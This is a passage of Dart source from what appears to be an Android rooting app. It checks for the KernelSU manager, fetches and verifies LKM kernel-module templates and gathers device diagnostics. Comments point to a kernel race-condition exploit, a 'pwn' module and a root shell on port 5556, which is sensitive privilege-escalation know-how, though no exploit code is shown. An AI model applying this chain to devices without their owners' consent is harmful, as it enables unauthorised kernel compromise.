    // 在途的异步结果可能带着阶段表里已经没有的 id ⇒ 忽略，不崩
    if (s == null) return;
    s.status = st;
    if (detail != null) s.detail = detail;
    notifyListeners();
  }

  /// 环境预检（两条链开跑前的第一道门）
  ///
  /// 判据与后果（**严格阻塞**）：
  /// - **没装 KernelSU 管理器** ⇒ 直接拦：读不到管理器版本就无法按版本校验 LKM；`su` 也由它释放。
  /// - **管理器 versionName / versionCode 读不到**（dumpsys 无输出 / 解析失败）⇒ 直接拦（「无法校验」）。
  /// - **LKM 模板跟本机管理器版本走**：预检按当前管理器版本做一次**本地**一致性确认
  ///   （`_resolveLocalKsuTemplate`：上传模板 → 同版本缓存；不联网）；模板缺失/与管理器不一致 ⇒
  ///   直接拦，提示在弹窗/选项页里「从 GitHub 获取」或「本地上传 LKM」后再开始
  ///   （启动时已检查过；这里再确认一次，防止中途换管理器版本/删了文件）。
  ///   98260 路线还要求 syms 表生成成功（模板 UND 全部能从离线符号表解析 + 含 `_printk`）。
  /// - `/data/adb/ksu` 不存在 ⇒ 只提示：它要等模块加载后、管理器被打开一次才会被创建。
  /// - **温度闸**（`_cooldownGate()`，用户档位 `optTempGate`）⇒ 两条路线共用的**统一预检**：
  ///   在预检末尾调一次（不受 [requireManager] 影响）；等满仍过热 ⇒ `_stop` + `lastError`，
  ///   预检不通过、两条路线都不会开始跑链；链内各阶段不再调用（98260 运行期间要求零 adb/spawn，§176）。
  /// [requireManager] 保留（PR #25 兼容）；新方向下 98260 的 ksud/libadbroot 也从管理器 APK 提取、
  /// 模板/版本闸也按管理器版本走，因此两条路线都需要管理器。
  Future<void> _preflight({bool requireManager = true}) async {
    final info = await _queryKsuInfoShell();
    _applyKsuInfo(info);
    final rawVer = info.rawVersionName;
    final rawVcode = info.rawVersionCode;

    final verTxt = ksuAppVersion.isEmpty
        ? ''
        : ' v$ksuAppVersion${ksuAppVersionCode == null ? '' : '（$ksuAppVersionCode）'}';
    _log('[pre] KernelSU 管理器：'
        '${ksuAppInstalled ? "已安装$verTxt（模板将按该版本校验/获取）" : "未安装（必需）"}');
    _log('[pre] /data/adb/ksu：${ksuDirReady ? "已初始化" : "未初始化（正常：加载模块后本 App 会自己跑 libksud.so install 创建）"}');
    if (suPath.isEmpty) {
      // 有些实现里 su 已在 PATH 上（/system/bin/su 由 sucompat 提供），但 /data/adb/ksu/bin 没有
      final t = await ShizukuShell.run('command -v su 2>/dev/null || echo -n');
      final w = t.out.trim();
      if (w.isNotEmpty) {
        _log('[pre] su：$w（可用；/data/adb/ksu 未初始化不影响）');
      } else {
        _log('[pre] su：尚未提供（管理器初始化后才有）');
      }
    } else {
      _log('[pre] su：$suPath');
    }

    // 双包共存检测：.debug 测试包和正式包会装在同一台机器上，各自都有 3s/5s 轮询。
    // 两个 App 同时往竞态窗口里 spawn shell，会明显推高 panic 率（真机踩过）。
    final dual = await ShizukuShell.run(
        'echo D=\$(pm path com.noworld.rootkit 2>/dev/null | head -1 | wc -l)'
        '; echo R=\$(ps -A -o NAME 2>/dev/null | grep -cx "com.noworld.rootkit")'
        '; echo B=\$(ps -A -o NAME 2>/dev/null | grep -cx "com.noworld.rootkit.debug")');
    final dInstalled = (RegExp(r'^D=(\d+)', multiLine: true).firstMatch(dual.out)?.group(1) ??
            '0') !=
        '0';
    final rAlive = int.tryParse(
            RegExp(r'^R=(\d+)', multiLine: true).firstMatch(dual.out)?.group(1) ?? '0') ??
        0;
    final bAlive = int.tryParse(
            RegExp(r'^B=(\d+)', multiLine: true).firstMatch(dual.out)?.group(1) ?? '0') ??
        0;
    if (dInstalled && rAlive > 0 && bAlive > 0) {
      _log('[pre] ⚠ 检测到正式包 com.noworld.rootkit 也在运行（两个 App 都在轮询）'
          '⇒ 会挤占竞态窗口、显著提高 panic 率。建议先执行：'
          'am force-stop com.noworld.rootkit（或临时卸载正式包），再跑本页');
      suggestions.add('正式包还在后台跑：先 `am force-stop com.noworld.rootkit` 或临时卸载它，'
          '否则两个 App 的定时轮询会互相干扰（panic 率明显上升）。');
    }

    if (!ksuAppInstalled) {
      _stage(StageId.env, StageStatus.failed, detail: '未安装 KernelSU 管理器');
      lastError = '未安装 KernelSU 管理器（me.weishu.kernelsu）：读不到管理器版本就无法按版本校验/获取 '
          'KernelSU LKM 模板。su 也由管理器释放，不装它整条链到 ⑧ 必失败：'
          '先装 KernelSU 管理器并打开一次，再回到本页点开始。';
      _log('[pre] ✗ 缺少 KernelSU 管理器 ⇒ 停止（无法读取版本；模板跟管理器版本走）');
      _setKsuTemplateState(KsuTemplateState.error, '未安装 KernelSU 管理器',
          error: '未安装 KernelSU 管理器（me.weishu.kernelsu）：模板跟管理器版本走，请先安装并打开一次');
      _advice();
      _stop = true;
      return;
    }
    final vc =
        checkKsuManagerVersion(versionNameRaw: rawVer, versionCodeRaw: rawVcode);
    if (!vc.ok || vc.versionCode == null) {
      _stage(StageId.env, StageStatus.failed, detail: '无法校验 KernelSU 管理器版本');
      lastError = vc.detail;
      _log('[pre] ✗ ${vc.detail}');
      _setKsuTemplateState(KsuTemplateState.error, '无法校验 KernelSU 管理器版本',
          error: vc.detail);
      _advice();
      _stop = true;
      return;
    }
    _log('[pre] ✓ KernelSU 管理器：${vc.detail}');
    if (!ksuDirReady) {
      _log('[pre] 提示：su 是管理器在**检测到内核后**释放到 /data/adb/ksu/bin 的；'
          '加载完模块本 App 会自动拉起一次 KernelSU（不需要点它的"安装"——那是解锁后改 boot.img 的流程）');
    }

    // ---- LKM 模板：开跑前再确认一次（只用本机已缓存/上传的，不自动下载；不一致 ⇒ 拦）----
    _stage(StageId.env, StageStatus.running, detail: '确认 KernelSU LKM 模板…');
    await _resolveLocalKsuTemplate(
        versionName: vc.versionName, versionCode: vc.versionCode!);
    if (!ksuTemplateReady) {
      _stage(StageId.env, StageStatus.failed, detail: 'KernelSU LKM 模板未就绪');
      lastError = 'KernelSU LKM 模板未就绪：${ksuTemplateNotReadyReason}'
          '（在弹窗/选项里点「从 GitHub 获取」或「本地上传 LKM」后再开始）';
      _log('[pre] ✗ $lastError');
      _advice();
      _stop = true;
      return;
    }
    _log('[pre] ✓ ${ksuTemplateStatus}');

    // ★ 统一温度闸（两条路线共用，与 requireManager 无关）：预检的最后一道门，
    //   通过后才开始跑链（64560 的 8 阶段 / 98260 的 ONE_SHOT 链都不再各自调）。
    //   运行期间绝不调用：98260 要求零 adb/spawn（§176）。
    await _cooldownGate();
    if (_stop) {
      if (lastError != null) {
        _log('[pre] ✗ 温度闸未通过 ⇒ 预检失败，本轮不开始跑链');
        _stage(StageId.env, StageStatus.failed, detail: '温度闸未通过（机身过热）');
        _advice();
      }
      return;
    }
  }

  // ---------------------------------------------------------------- KernelSU LKM 模板（跟管理器版本走）

  /// 把 shell 读到的管理器/内核现场写进字段
  void _applyKsuInfo(_KsuInfo info) {
    ksuAppInstalled = info.installed;
    ksuAppVersion = normalizeKsuVersionName(info.rawVersionName);
    ksuAppVersionCode = parseKsuVersionCode(info.rawVersionCode);
    ksuDirReady = info.ksuDirReady;
    suPath = info.suPath;
    ksuApkPath = info.apkPath;
    ksuKernelRelease = info.kernelRelease;
    if (info.arch.isNotEmpty) ksuArch = info.arch;
    ksuAndroidRelease = info.androidRelease;
  }

  /// 一次 shell 读全：管理器装没装 / versionName / versionCode / /data/adb/ksu / su /
  /// 管理器 APK 路径 / uname -r / uname -m / ro.build.version.release
  Future<_KsuInfo> _queryKsuInfoShell() async {
    final r = await ShizukuShell.run(
        'echo APP=\$(pm list packages 2>/dev/null | grep -c me.weishu.kernelsu)'
        '; D=\$(dumpsys package me.weishu.kernelsu 2>/dev/null)'
        '; echo VER=\$(echo "\$D" | sed -n "s/.*versionName=//p" | head -1)'
        '; echo VCODE=\$(echo "\$D" | sed -n "s/.*versionCode=//p" | head -1)'
        '; echo DIR=\$(ls -d /data/adb/ksu 2>/dev/null | head -1)'
        '; echo SU=\$(command -v su 2>/dev/null)'
        '; echo SUM=\$(ls /data/adb/ksu/bin/su 2>/dev/null)'
        '; echo APK=\$(pm path me.weishu.kernelsu 2>/dev/null | head -1 | sed "s/^package://")'
        '; echo KREL=\$(uname -r 2>/dev/null)'
        '; echo ARCH=\$(uname -m 2>/dev/null)'
        '; echo ANDR=\$(getprop ro.build.version.release 2>/dev/null)');
    final out = r.out;
    String g(String k) =>
        RegExp('^$k=(.*)\$', multiLine: true).firstMatch(out)?.group(1)?.trim() ??
        '';
    var su = RegExp(r'^SU=(\S+)', multiLine: true).firstMatch(out)?.group(1) ?? '';
    if (su.isEmpty) {
      su = RegExp(r'^SUM=(\S+)', multiLine: true).firstMatch(out)?.group(1) ?? '';
    }
    return _KsuInfo(
      rawOut: out,
      installed: (RegExp(r'^APP=(\d+)', multiLine: true).firstMatch(out)?.group(1) ??
              '0') !=
          '0',
      rawVersionName: g('VER'),
      rawVersionCode: g('VCODE'),
      ksuDirReady: RegExp(r'^DIR=/', multiLine: true).hasMatch(out),
      suPath: su,
      apkPath: g('APK'),
      kernelRelease: g('KREL'),
      arch: g('ARCH'),
      androidRelease: g('ANDR'),
    );
  }

  void _setKsuTemplateState(KsuTemplateState st, String status, {String? error}) {
    ksuTemplateState = st;
    ksuTemplateStatus = status;
    ksuTemplateError = error;
    ksuTemplateProgress = null;
    // 模板状态变了：刷新建议卡（否则刚就绪/刚失败后建议还是旧的）
    if (!running) _advice();
    notifyListeners();
  }

  void _setKsuTemplateProgress(String status, double? progress) {
    ksuTemplateState = KsuTemplateState.downloading;
    ksuTemplateStatus = status;
    ksuTemplateError = null;
    ksuTemplateProgress = progress;
    notifyListeners();
  }

  void _failKsuTemplate(String msg) {
    _setKsuTemplateState(KsuTemplateState.error, 'LKM 模板未就绪', error: msg);
  }

  /// 检查本机管理器版本并确认**本地**（上传/同版本缓存）有没有可用的 LKM 模板。
  ///
  /// **不联网**（owner：不自动下载）：缺失/不一致 ⇒ `ksuTemplateState == missing`，
  /// 由界面弹窗让用户选「从 GitHub 获取 / 本地上传 / 取消」。
  /// 启动时 / Shizuku 授权后 / 选项里重试走这里；预检里直接调 [_resolveLocalKsuTemplate]。
  Future<void> checkKsuTemplate({String trigger = ''}) {
    final cur = _ksuTemplateFuture;
    if (cur != null) return cur;
    final f = _checkKsuTemplateInner(trigger);
    _ksuTemplateFuture = f;
    return f.whenComplete(() {
      if (identical(_ksuTemplateFuture, f)) _ksuTemplateFuture = null;
    });
  }

  Future<void> _checkKsuTemplateInner(String trigger) async {
    // 跑链期间不做额外探测（§176：98260 运行期零 adb/spawn）
    if (busy) return;
    final tag = trigger.isEmpty ? '' : '（$trigger）';
    _setKsuTemplateState(KsuTemplateState.checking, '正在检查 KernelSU LKM 模板$tag…');
    final okPerm = await ShizukuShell.checkPermission();
    if (!okPerm) {
      _setKsuTemplateState(KsuTemplateState.idle, '等待 Shizuku 授权后检查 KernelSU LKM 模板');
      return;
    }
    final info = await _queryKsuInfoShell();
    _applyKsuInfo(info);
    if (!info.installed) {
      _setKsuTemplateState(KsuTemplateState.error, '未安装 KernelSU 管理器',
          error: '未安装 KernelSU 管理器（me.weishu.kernelsu）：模板跟管理器版本走，请先安装并打开一次');
      return;
    }
    final vc = checkKsuManagerVersion(
        versionNameRaw: info.rawVersionName, versionCodeRaw: info.rawVersionCode);
    if (!vc.ok || vc.versionCode == null) {
      _setKsuTemplateState(KsuTemplateState.error, '无法校验 KernelSU 管理器版本',
          error: vc.detail);
      return;
    }
    _log('[ksu] 检查本地 LKM 模板$tag：管理器 ${vc.label}');
    await _resolveLocalKsuTemplate(
        versionName: vc.versionName, versionCode: vc.versionCode!);
  }

  /// 本地解析模板（上传 → 同版本缓存；**不联网**）。找到且校验通过 ⇒ ready；否则 missing。
  /// 缓存按版本区分（文件名带 assetName/versionName/versionCode）：管理器升级/降级/重装后
  /// 旧缓存不命中且被清掉，上传模板的 meta 版本不一致也会作废。
  Future<void> _resolveLocalKsuTemplate({
    required String versionName,
    required int versionCode,
  }) async {
    final assetName = ksuLkmAssetName(
      unameR: ksuKernelRelease,
      androidRelease: ksuAndroidRelease,
      arch: ksuArch.isEmpty ? 'aarch64' : ksuArch,
    );
    if (assetName != null) ksuTemplateAssetName = assetName;
    final filesDir = await ShizukuShell.filesDir();
    final store = KsuTemplateStore(filesDir);
    var hadStale = false;
    var staleDesc = '';

    // 1) 本地上传的模板（优先级最高；管理器版本变了 ⇒ 失效并删掉）
    final up = await store.readUploaded();
    if (up != null) {
      final meta = up.meta;
      final sameVer =
          meta.versionName == versionName && meta.versionCode == versionCode;
      final chk = sameVer
          ? checkKsuLkmMatchesManager(
              managerVersionCode: versionCode, lkm: up.bytes)
          : null;
      if (sameVer && chk != null && chk.ok) {
        await _applyKsuTemplateBytes(up.bytes,
            source: KsuTemplateSource.uploaded,
            versionName: versionName,
            versionCode: versionCode,
            uploadName: meta.name);
        return;
      }
      hadStale = true;
      staleDesc = '当前管理器 v$versionName（$versionCode）与已上传的 LKM 不一致'
          '（上传时管理器 v${meta.versionName} / ${meta.versionCode}'
          '${chk == null ? '' : '；${chk.detail}'}）';
      _log('[ksu] $staleDesc ⇒ 作废已上传的模板');
      await store.clearUploaded();
    } else if (filesDir.isNotEmpty) {
      await store.clearUploaded(); // 只残留一个文件时也清掉
    }

    // 2) 同版本缓存（旧版本缓存清掉）
    if (assetName == null) {
      final msg = '无法从内核信息推导 KernelSU LKM 资产名（uname -r='
          '${ksuKernelRelease.isEmpty ? '?' : ksuKernelRelease} · arch=${ksuArch.isEmpty ? '?' : ksuArch} '
          '· android=${ksuAndroidRelease.isEmpty ? '?' : ksuAndroidRelease}）；'
          'KernelSU Release 的 LKM 资产形如 lkm-aarch64-android16-6.12_kernelsu.ko';
      _setKsuTemplateState(KsuTemplateState.error, '无法推导 LKM 资产名', error: msg);
      _log('[ksu] ✗ $msg');
      return;
    }
    final keepName = ksuTemplateCacheFileName(
        assetName: assetName, versionName: versionName, versionCode: versionCode);
    final purged = await store.purgeCacheExcept(keepName);
    if (purged > 0) {
      hadStale = true;
      _log('[ksu] 已清理 $purged 个旧版本 LKM 缓存（当前管理器 v$versionName / $versionCode）');
      if (staleDesc.isEmpty) {
        staleDesc = '当前管理器 v$versionName（$versionCode）与旧 LKM 缓存不一致，旧缓存已清除';
      }
    }
    if (filesDir.isNotEmpty) {
      final cached = await store.readCache(
          assetName: assetName,
          versionName: versionName,
          versionCode: versionCode);
      if (cached != null) {
        final chk = checkKsuLkmMatchesManager(
            managerVersionCode: versionCode, lkm: cached);
        if (chk.ok) {
          await _applyKsuTemplateBytes(cached,
              source: KsuTemplateSource.cache,
              versionName: versionName,
              versionCode: versionCode);
          return;
        }
        hadStale = true;
        staleDesc = '缓存的 LKM 校验失败：${chk.detail}';
        _log('[ksu] $staleDesc ⇒ 删除缓存');
        await store.clearCache();
      }
    }

    // 3) 没有可用模板 ⇒ missing（弹窗让用户选：从 GitHub 获取 / 本地上传 / 取消）
    ksuTemplateBytes = null;
    ksuTemplateSourceLabel = '';
    ksuTemplateVersionLabel = '';
    ksuTemplateSha256 = '';
    ksuTemplateVersionCode = 0;
    ksuTemplateIsUploaded = false;
    ksuTemplateUploadName = '';
    ksuSymsText = '';
    ksuSymsOk = false;
    ksuUndCount = 0;
    ksuUndMissing = 0;
    ksuSymsProblem = '';
    final msg = hadStale && staleDesc.isNotEmpty
        ? staleDesc
        : '没有 LKM 缓存（管理器 v$versionName / $versionCode）';
    _setKsuTemplateState(
      KsuTemplateState.missing,
      '$msg —— 需要获取与本机管理器同版本的 KernelSU LKM（$assetName）',
      error: msg,
    );
    _log('[ksu] $msg ⇒ 需要用户选择：从 GitHub 获取 / 本地上传 / 取消');
  }

  Future<bool> _applyKsuTemplateBytes(
    Uint8List bytes, {
    required KsuTemplateSource source,
    required String versionName,
    required int versionCode,
    String uploadName = '',
  }) async {
    final chk =
        checkKsuLkmMatchesManager(managerVersionCode: versionCode, lkm: bytes);
    if (!chk.ok) {
      _failKsuTemplate(chk.detail);
      _log('[ksu] ✗ 模板校验失败（${source.label}）：${chk.detail}');
      return false;
    }
    final symsOk = await _generateSymsTable(bytes);
    ksuTemplateBytes = bytes;
    ksuTemplateVersionCode = versionCode;
    ksuTemplateVersionLabel = 'v$versionName / $versionCode';
    ksuTemplateSha256 = chk.sha256Hex;
    ksuTemplateSourceLabel = source.label;
    ksuTemplateIsUploaded = source == KsuTemplateSource.uploaded;
    ksuTemplateUploadName = uploadName;
    final assetPart =
        ksuTemplateAssetName.isEmpty ? '' : ' · $ksuTemplateAssetName';
    final status =
        'LKM ${ksuTemplateVersionLabel} 就绪（${source.label}$assetPart · ${(bytes.length / 1024).toStringAsFixed(0)}KB）'
        '${symsOk ? '' : ' · syms 表不可用：$ksuSymsProblem'}';
    _setKsuTemplateState(KsuTemplateState.ready, status);
    _log('[ksu] ✓ $status');
    return true;
  }

  Future<bool> _generateSymsTable(Uint8List lkm) async {
    try {
      final table = await _loadKallsymsTable();
      final res = buildKsuSymsTable(
        lkm: lkm,
        table: table,
        keep: kKsu98260SymsKeep.toSet(),
      );
      ksuUndCount = res.undCount;
      ksuUndMissing = res.missing.length;
      ksuSymsText = res.text;
      ksuSymsOk = res.ok;
      ksuSymsProblem = res.ok ? '' : res.detail;
      _log('[ksu] syms 表：${res.detail}');
      return res.ok;
    } catch (e) {
      ksuUndCount = 0;
      ksuUndMissing = 0;
      ksuSymsText = '';
      ksuSymsOk = false;
      ksuSymsProblem = '$e';
      _log('[ksu] syms 表生成失败：$e');
      return false;
    }
  }

  Future<Map<String, int>> _loadKallsymsTable() async {
    final cached = _ksymsTableCache;
    if (cached != null) return cached;
    final raw = await rootBundle.load('assets/kallsyms_6.12.58.bin.gz');
    final table = loadKallsymsTableGz(
        raw.buffer.asUint8List(raw.offsetInBytes, raw.lengthInBytes));
    _ksymsTableCache = table;
    return table;
  }

  /// 用户点「从 GitHub 获取」：按管理器 versionName 取 Release → 下载内核对应 LKM
  /// → 校验（sha256/ELF64 aarch64/welcome version == 管理器 versionCode）→ 按版本缓存 → 生成 syms。
  ///
  /// **不自动调用**（owner：不自动下载）；进度写到 [ksuTemplateStatus] / [ksuTemplateProgress]。
  Future<KsuActionResult> fetchKsuTemplateFromGitHub() async {
    if (_ksuDownloading) {
      return const KsuActionResult(false, message: '正在获取 LKM，请稍候…');
    }
    if (!await ShizukuShell.checkPermission()) {
      return const KsuActionResult(false,
          message: 'Shizuku 未授权：读不到本机管理器版本，请先授权 Shizuku 再试');
    }
    _ksuDownloading = true;
    try {
      final info = await _queryKsuInfoShell();
      _applyKsuInfo(info);
      if (!info.installed) {
        _setKsuTemplateState(KsuTemplateState.error, '未安装 KernelSU 管理器',
            error: '未安装 KernelSU 管理器（me.weishu.kernelsu）：请先安装并打开一次');
        return const KsuActionResult(false, message: '未安装 KernelSU 管理器');
      }
      final vc = checkKsuManagerVersion(
          versionNameRaw: info.rawVersionName, versionCodeRaw: info.rawVersionCode);
      if (!vc.ok || vc.versionCode == null) {
        _setKsuTemplateState(KsuTemplateState.error, '无法校验 KernelSU 管理器版本',
            error: vc.detail);
        return KsuActionResult(false, message: vc.detail);
      }
      final versionName = vc.versionName;
      final versionCode = vc.versionCode!;
      final assetName = ksuLkmAssetName(
        unameR: ksuKernelRelease,
        androidRelease: ksuAndroidRelease,
        arch: ksuArch.isEmpty ? 'aarch64' : ksuArch,
      );
      if (assetName == null) {
        final msg = '无法从内核信息推导 KernelSU LKM 资产名（uname -r='
            '${ksuKernelRelease.isEmpty ? '?' : ksuKernelRelease} · arch=${ksuArch.isEmpty ? '?' : ksuArch} '
            '· android=${ksuAndroidRelease.isEmpty ? '?' : ksuAndroidRelease}）';
        _setKsuTemplateState(KsuTemplateState.error, '无法推导 LKM 资产名', error: msg);
        _log('[ksu] ✗ $msg');
        return KsuActionResult(false, message: msg);
      }
      ksuTemplateAssetName = assetName;
      _setKsuTemplateProgress('正在查询 GitHub Release v$versionName…', null);
      final rel = await fetchKsuRelease(versionName);
      final asset = pickKsuLkmAsset(rel, assetName);
      if (asset == null) {
        final have = rel.lkmNames;
        final msg =
            'GitHub Release ${rel.tag.isEmpty ? 'v$versionName' : rel.tag} 里没有 $assetName'
            '${have.isEmpty ? '（没有任何 lkm-* 资产）' : '（可选：${have.join(', ')}）'}';
        _setKsuTemplateState(KsuTemplateState.error, 'GitHub 没有对应 LKM 资产', error: msg);
        _log('[ksu] ✗ $msg');
        return KsuActionResult(false, message: msg);
      }
      _log('[ksu] 下载 ${asset.name}（${asset.size > 0 ? '${(asset.size / 1024).toStringAsFixed(0)}KB · ' : ''}'
          '${asset.hasSha256 ? 'digest sha256 ${ksuShortHash(asset.sha256Hex)}' : '无 digest'}）← ${asset.url}');
      _setKsuTemplateProgress('正在下载 $assetName（0%）…', 0);
      var lastPct = -1;
      final data = await downloadKsuLkm(asset, onProgress: (recv, total) {
        final t = total > 0 ? total : asset.size;
        if (t <= 0) {
          _setKsuTemplateProgress(
              '正在下载 $assetName（${(recv / 1024).toStringAsFixed(0)}KB）…', null);
          return;
        }
        final pct = ((recv * 100) ~/ t).clamp(0, 100);
        if (pct == lastPct) return;
        lastPct = pct;
        _setKsuTemplateProgress(
            '正在下载 $assetName（$pct% · ${(recv / 1024).toStringAsFixed(0)}/${(t / 1024).toStringAsFixed(0)}KB）…',
            pct / 100.0);
      });
      _setKsuTemplateProgress('正在校验 LKM 并生成 syms 表…', null);
      final chk =
          checkKsuLkmMatchesManager(managerVersionCode: versionCode, lkm: data);
      if (!chk.ok) throw KsuLkmException(chk.detail);
      final filesDir = await ShizukuShell.filesDir();
      final store = KsuTemplateStore(filesDir);
      final cachedOk = await store.writeCache(
          assetName: assetName,
          versionName: versionName,
          versionCode: versionCode,
          bytes: data);
      if (!cachedOk) {
        _log('[ksu] ⚠ 模板缓存写盘失败（${filesDir.isEmpty ? '拿不到 App 私有目录' : '权限/空间？'}）：本次可用，下次启动需重新获取');
      }
      final ok = await _applyKsuTemplateBytes(data,
          source: KsuTemplateSource.download,
          versionName: versionName,
          versionCode: versionCode);
      if (!ok) {
        return KsuActionResult(false, message: ksuTemplateError ?? '模板校验失败');
      }
      final msg =
          '已获取并缓存 LKM v$versionName / $versionCode（$assetName）${ksuSymsOk ? '' : '；但 syms 表不可用：$ksuSymsProblem'}';
      _log('[ksu] ✓ $msg');
      return KsuActionResult(true, message: msg);
    } catch (e) {
      final msg = ksuLkmErrorText(e);
      _log('[ksu] ✗ 从 GitHub 获取 LKM 失败：$msg');
      _setKsuTemplateState(KsuTemplateState.error, '从 GitHub 获取 LKM 失败',
          error: '$msg\n可以重试，或用「本地上传 LKM」离线兜底');
      return KsuActionResult(false, message: msg);
    } finally {
      _ksuDownloading = false;
      if (ksuTemplateState == KsuTemplateState.downloading) {
        ksuTemplateProgress = null;
        notifyListeners();
      }
    }
  }

  /// 使用内置兜底模板（仅当管理器版本 == 内置模板版本 3.3.2 / 32767；不自动选，用户在弹窗里点）
  Future<KsuActionResult> useBundledKsuTemplate() async {
    if (!ksuBundledTemplateSelectable) {
      return const KsuActionResult(false,
          message: '内置模板是 KernelSU v$kKsuBundledTemplateVersion（$kKsuBundledTemplateVersionCode），'
              '与当前管理器版本不一致，不能使用');
    }
    try {
      final raw = await rootBundle.load('assets/ksu_template.ko.gz');
      final bytes = Uint8List.fromList(gzip.decode(
          raw.buffer.asUint8List(raw.offsetInBytes, raw.lengthInBytes)));
      final ok = await _applyKsuTemplateBytes(bytes,
          source: KsuTemplateSource.bundled,
          versionName: ksuAppVersion,
          versionCode: ksuAppVersionCode!);
      if (!ok) {
        return KsuActionResult(false, message: ksuTemplateError ?? '内置模板校验失败');
      }
      if (ksuTemplateAssetName.isNotEmpty) {
        final filesDir = await ShizukuShell.filesDir();
        await KsuTemplateStore(filesDir).writeCache(
            assetName: ksuTemplateAssetName,
            versionName: ksuAppVersion,
            versionCode: ksuAppVersionCode!,
            bytes: bytes);
      }
      return const KsuActionResult(true,
          message: '已使用内置兜底模板 v$kKsuBundledTemplateVersion / $kKsuBundledTemplateVersionCode'
              '（与在线资产逐字节一致）');
    } catch (e) {
      _failKsuTemplate('读取内置模板失败：$e');
      return KsuActionResult(false, message: '读取内置模板失败：$e');
    }
  }

  /// 弹窗/选项页：让用户选本地 .ko 并作为当前模板（走与在线下载相同的校验）。
  Future<KsuActionResult> pickAndUploadKsuTemplate() async {
    final picked = await ShizukuShell.pickKoFile();
    if (picked == null) {
      return const KsuActionResult(false,
          cancelled: true, message: '已取消（或读取失败 / 文件超过 8MB）');
    }
    return uploadKsuTemplateBytes(picked.bytes, name: picked.name);
  }

  /// 校验并保存上传的本地 .ko（ELF64 aarch64 + welcome version == 当前管理器 versionCode）。
  Future<KsuActionResult> uploadKsuTemplateBytes(Uint8List bytes,
      {String name = ''}) async {
    if (!await ShizukuShell.checkPermission()) {
      return const KsuActionResult(false,
          message: 'Shizuku 未授权：读不到本机管理器版本，无法校验上传的 .ko（请先授权 Shizuku）');
    }
    final info = await _queryKsuInfoShell();
    _applyKsuInfo(info);
    if (!info.installed) {
      return const KsuActionResult(false,
          message: '未安装 KernelSU 管理器：无法确定要校验的 versionCode');
    }
    final vc = checkKsuManagerVersion(
        versionNameRaw: info.rawVersionName, versionCodeRaw: info.rawVersionCode);
    if (!vc.ok || vc.versionCode == null) {
      return KsuActionResult(false, message: vc.detail);
    }
    final assetName = ksuLkmAssetName(
      unameR: ksuKernelRelease,
      androidRelease: ksuAndroidRelease,
      arch: ksuArch.isEmpty ? 'aarch64' : ksuArch,
    );
    if (assetName != null) ksuTemplateAssetName = assetName;
    final chk = checkKsuLkmMatchesManager(
        managerVersionCode: vc.versionCode!, lkm: bytes);
    if (!chk.ok) {
      _log('[ksu] ✗ 上传的模板校验失败（${name.isEmpty ? '未命名.ko' : name}）：${chk.detail}');
      return KsuActionResult(false, message: '校验失败：${chk.detail}');
    }
    final filesDir = await ShizukuShell.filesDir();
    final store = KsuTemplateStore(filesDir);
    final saved = await store.saveUploaded(
      bytes,
      name: name,
      versionName: vc.versionName,
      versionCode: vc.versionCode!,
      sha256Hex: chk.sha256Hex,
    );
    if (!saved) {
      _log('[ksu] ⚠ 上传模板写盘失败（${filesDir.isEmpty ? '拿不到 App 私有目录' : '权限/空间？'}）：本次可用，下次启动需重新上传');
    }
    final ok = await _applyKsuTemplateBytes(bytes,
        source: KsuTemplateSource.uploaded,
        versionName: vc.versionName,
        versionCode: vc.versionCode!,
        uploadName: name);
    if (!ok) {
      return KsuActionResult(false, message: ksuTemplateError ?? '模板校验失败');
    }
    final msg =
        '已上传并设为当前模板：${ksuTemplateStatus}${saved ? '' : '（缓存写盘失败，仅本次有效）'}';
    _log('[ksu] ✓ $msg');
    return KsuActionResult(true, message: msg);
  }

  /// 清除 LKM 模板缓存（上传 + 下载缓存）→ 重新按管理器版本检查（变回 missing，弹窗可重选）
  Future<KsuActionResult> clearKsuTemplateCache() async {
    final filesDir = await ShizukuShell.filesDir();
    final store = KsuTemplateStore(filesDir);
    await store.clearUploaded();
    await store.clearCache();
    ksuTemplateBytes = null;
    ksuTemplateSourceLabel = '';
    ksuTemplateVersionLabel = '';
    ksuTemplateSha256 = '';
    ksuTemplateVersionCode = 0;
    ksuTemplateIsUploaded = false;
    ksuTemplateUploadName = '';
    ksuSymsText = '';
    ksuUndCount = 0;
    ksuUndMissing = 0;
    ksuSymsOk = false;
    ksuSymsProblem = '';
    _log('[ksu] 已清除 LKM 模板缓存（上传 + 下载缓存）');
    if (ksuAppInstalled &&
        ksuAppVersion.isNotEmpty &&
        ksuAppVersionCode != null) {
      await _resolveLocalKsuTemplate(
          versionName: ksuAppVersion, versionCode: ksuAppVersionCode!);
    } else {
      _setKsuTemplateState(KsuTemplateState.idle, '已清除 LKM 缓存；请重新检查/获取模板');
    }
    return const KsuActionResult(true, message: '已清除 LKM 模板缓存');
  }

  // ---------------------------------------------------------------- 诊断（无法 adb 时靠它排障）
  //
  // 全部输出到 App 日志，用户截图就能定位问题。字段前缀统一 `[diag:<阶段>]` / `[diag-root:<阶段>]`。

  /// shell 侧（uid 2000）能看到的现状：SELinux、机型、模块、KSU 管理器与 su 路径
  Future<List<String>> _diag(String tag) async {
    final out = <String>[];
    try {
      final r = await ShizukuShell.run('echo ENF=\$(getenforce 2>/dev/null)'
          '; echo MODEL=\$(getprop ro.product.model)'
          '; echo FP=\$(getprop ro.build.fingerprint)'
          '; echo KREL=\$(uname -r)'
          '; echo MODS=\$(grep -E "^(pwn|kernelsu)" /proc/modules 2>/dev/null | cut -d" " -f1 | tr "\\n" ",")'
          '; echo KSUAPP=\$(pm list packages 2>/dev/null | grep -c me.weishu.kernelsu)'
          '; echo KSUDIR=\$(ls -d /data/adb/ksu 2>/dev/null | head -1)'
          '; echo KSUBIN=\$(ls /data/adb/ksu/bin 2>/dev/null | tr "\\n" ",")'
          '; echo SU_WHICH=\$(command -v su 2>/dev/null)'
          '; echo SU_SYS=\$(ls -l /system/bin/su 2>/dev/null | tr -s " " | cut -d" " -f1,9-)'
          '; echo SU_KSU=\$(ls -l /data/adb/ksu/bin/su 2>/dev/null | tr -s " " | cut -d" " -f1,9-)'
          '; echo SU_RAMDISK=\$(ls -l /debug_ramdisk/su 2>/dev/null | tr -s " " | cut -d" " -f1,9-)'
          '; echo CTX=\$(id -Z 2>/dev/null)');
      for (final line in r.out.split('\n')) {
        final t = line.trim();
        if (t.isNotEmpty) out.add(t);
      }
    } catch (_) {}
    _log('[diag:$tag] ' + out.join(' | '));
    return out;
  }

  /// root 侧（走 5556 自己的 root shell）才能看到的：内核符号、dmesg、KSU 目录权限
  ///
  /// 顺带核对「内核镜像是否与本机标定的一致」：用 5 个符号相对 _stext 的偏移和本机镜像比对。
